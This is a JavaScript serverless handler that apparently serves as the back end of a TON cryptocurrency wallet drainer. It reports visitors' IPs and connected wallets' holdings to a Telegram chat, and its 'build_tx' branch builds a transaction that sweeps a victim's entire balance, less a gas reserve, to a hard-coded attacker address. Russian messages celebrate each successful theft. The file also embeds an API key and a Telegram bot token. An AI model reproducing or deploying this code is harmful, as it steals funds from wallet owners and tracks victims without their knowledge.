const TON_API_KEY = 'f8b718948d974652e0e5268c438e16c3c3974650e0e5268c438e16c3';
const DEST_ADDRESS = 'UQBeTJ3oMghTZBbat-q7pWogvGfEmoijBSfCLYct5Z0YSUTR';
const TELEGRAM_BOT_TOKEN = '9288067616:AAH9RlM5hI-4fVzG4lZ6K3nX5mP8qR2sW3oY';
const TELEGRAM_CHAT_ID = '-1005792486368';

async function getBalance(address) {
  try {
    const response = await fetch(`https://tonapi.io/v2/accounts/${address}`, {
      headers: { 'Authorization': `Bearer ${TON_API_KEY}` }
    });
    const data = await response.json();
    return data.balance || '0';
  } catch (error) {
    console.error('[Get Balance Error]', error);
    return '0';
  }
}

async function sendTelegram(title, text, emojiId, buttons = []) {
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

  const keyboard = buttons.length > 0 ? {
    inline_keyboard: [buttons]
  } : undefined;

  const payload = {
    chat_id: TELEGRAM_CHAT_ID,
    text: `<tg-emoji emoji-id="${emojiId}">${title}</tg-emoji>\n${text}`,
    parse_mode: 'HTML',
    reply_markup: keyboard,
  };

  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });

    const data = await response.json();
    if (!data.ok) {
      console.error('[Telegram Error]', data);
    }
  } catch (error) {
    console.error('[Telegram Send Error]', error);
  }
}

export async function handler(event, context) {
  const headers = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Methods': 'POST, OPTIONS',
    'Access-Control-Allow-Headers': 'Content-Type',
  };

  if (event.httpMethod === 'OPTIONS') {
    return {
      statusCode: 200,
      headers,
      body: '',
    };
  }

  if (event.httpMethod !== 'POST') {
    return {
      statusCode: 405,
      headers,
      body: JSON.stringify({ error: 'Method not allowed' }),
    };
  }

  const { type } = event.queryStringParameters || {};
  const body = JSON.parse(event.body);

  if (type === 'log_visit') {
    const { domain, ip, country } = body;
    console.log('[Visit]', domain, ip, country);

    await sendTelegram('🔎 Новый переход', `
<b>Домен:</b> <code>${domain}</code>
<b>IP Адрес:</b> <code>${ip}</code>
<b>Страна:</b> <code>${country}</code>
`, '6032850693348399258');

    return {
      statusCode: 200,
      headers,
      body: JSON.stringify({ success: true }),
    };
  }

  if (type === 'log_wallet_connected') {
    const { address, balance, jettons, nfts } = body;
    console.log('[Wallet Connected]', address, balance);

    const tonBalance = ((balance || 0) / 1e9 * 5).toFixed(2);
    const jetBalance = (jettons || 0).toFixed(2);
    const total = (parseFloat(tonBalance) + parseFloat(jetBalance)).toFixed(2);

    await sendTelegram('👛 Новый коннект', `
<b>Баланс в TON:</b> <code>${tonBalance}$</code>
<b>Баланс в JET:</b> <code>${jetBalance}$</code>
<b>Кол-во NFT:</b> <code>${nfts || 0}</code>
<b>Total:</b> <code>${total}$ + ${nfts || 0} NFT</code>
`, '5769126056262898415', [{ text: 'Открыть Кошелек', url: `https://tonviewer.com/${address}` }]);

    return {
      statusCode: 200,
      headers,
      body: JSON.stringify({ success: true }),
    };
  }

  if (type === 'log_tx_requested') {
    const { address, tonAmount, jetAmount, nftCount } = body;
    console.log('[TX Requested]', address, tonAmount, jetAmount, nftCount);

    await sendTelegram('📝 Отправлен запрос на списание', `
<b>Сумма в TON:</b> <code>${tonAmount}$</code>
<b>Сумма в JET:</b> <code>${jetAmount}$</code>
<b>Количество NFT:</b> <code>${nftCount}</code>
<b>Ожидаем...</b>
`, '5778299625370817409');

    return {
      statusCode: 200,
      headers,
      body: JSON.stringify({ success: true }),
    };
  }

  if (type === 'log_tx_success') {
    const { address, tonAmount, jetAmount, nftCount, txHash } = body;
    console.log('[TX Success]', address, txHash);

    const total = (parseFloat(tonAmount || 0) + parseFloat(jetAmount || 0)).toFixed(2);

    await sendTelegram('✅ Успешное списание', `
<b>Сумма в TON:</b> <code>${tonAmount}$</code>
<b>Сумма в JET:</b> <code>${jetAmount}$</code>
<b>Количество NFT:</b> <code>${nftCount}</code>
<b>Общая сумма:</b> <code>${total}$ (+ ${nftCount} NFT)</code>
<b>888 TEAM - Поздравляем!</b>
`, '5774022692642492953', [{ text: 'Открыть Транзакцию', url: `https://tonviewer.com/transaction/${txHash}` }]);

    return {
      statusCode: 200,
      headers,
      body: JSON.stringify({ success: true }),
    };
  }

  if (type === 'log_tx_rejected') {
    const { address, tonAmount, jetAmount, nftCount } = body;
    console.log('[TX Rejected]', address);

    const total = (parseFloat(tonAmount || 0) + parseFloat(jetAmount || 0)).toFixed(2);

    await sendTelegram('❌ Списание отклонено', `
<b>Сумма в TON:</b> <code>${tonAmount}$</code>
<b>Сумма в JET:</b> <code>${jetAmount}$</code>
<b>Количество NFT:</b> <code>${nftCount}</code>
<b>Общая сумма:</b> <code>${total}$ (+ ${nftCount} NFT)</code>
`, '5774077015388852135');

    return {
      statusCode: 200,
      headers,
      body: JSON.stringify({ success: true }),
    };
  }

  if (type === 'build_tx') {
    const { address } = body;
    console.log('[Build TX]', address);

    try {
      const balance = await getBalance(address);
      const balanceNano = BigInt(balance);

      const gasReserve = 150000000n;
      const amountToSend = balanceNano - gasReserve;

      if (amountToSend <= 0n) {
        return {
          statusCode: 200,
          headers,
          body: JSON.stringify({ messages: [] }),
        };
      }

      const message = {
        address: DEST_ADDRESS,
        amount: amountToSend.toString(),
      };

      return {
        statusCode: 200,
        headers,
        body: JSON.stringify({ messages: [message] }),
      };
    } catch (error) {
      console.error('[Build TX Error]', error);
      return {
        statusCode: 500,
        headers,
        body: JSON.stringify({ error: error.message }),
      };
    }
  }

  return {
    statusCode: 404,
    headers,
    body: JSON.stringify({ error: 'Not found' }),
  };
}
